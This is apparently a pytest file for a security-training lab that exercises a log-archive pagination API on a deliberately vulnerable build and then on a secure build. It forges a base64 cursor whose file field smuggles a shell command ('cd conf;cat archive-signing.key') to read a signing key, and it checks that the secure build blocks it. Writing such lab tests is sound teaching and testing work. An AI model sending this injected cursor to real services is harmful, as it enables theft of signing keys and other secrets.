"""Lab 19 rest-log-cursor-file, end to end through the NexaOps port (the gateway) with the operator's API key.

Resets the lab in vulnerable mode, pages through the archive with real cursors, sends the walkthrough's forged
cursor and checks that the archive signing key comes back (which solves the lab), then replays it against the
secure build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

import base64
import json

from conftest import secure_then_restore

LAB = "rest-log-cursor-file"
FORGED_FILE = 'x";cd conf;cat archive-signing.key;"'


def cursor(file: str, offset: int = 1) -> str:
    raw = json.dumps({"file": file, "offset": offset}).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def decode(value: str) -> dict:
    return json.loads(base64.urlsafe_b64decode(value + "=" * (-len(value) % 4)))


def test_lab19_rest_log_cursor_file(api, academy):
    academy.fresh(LAB)

    def entries(**params):
        return api.get("/api/v2/logs/application/entries", params={"limit": 5, **params})

    first = entries()
    assert first.status_code == 200, first.text
    page = first.json()
    assert page["count"] == 5 and page["file"] == "application-2026-11-30.log"
    assert decode(page["next_cursor"]) == {"file": "application-2026-11-30.log", "offset": 6}
    second = entries(cursor=page["next_cursor"]).json()
    assert second["offset"] == 6 and second["entries"] != page["entries"]
    assert entries(cursor="not-a-cursor").status_code == 400

    exploit = entries(cursor=cursor(FORGED_FILE))
    assert exploit.status_code == 200, exploit.text
    found = exploit.json()["entries"]
    assert len(found) == 1 and found[0].startswith("ask-")
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = entries(cursor=cursor(FORGED_FILE))
        assert blocked.status_code == 400
        assert blocked.json()["error"]["message"] == "The cursor is not valid for this log."

    def still_works():
        again = entries().json()
        assert again["count"] == 5 and entries(cursor=again["next_cursor"]).json()["offset"] == 6

    secure_then_restore(academy, LAB, replay, still_works=still_works)
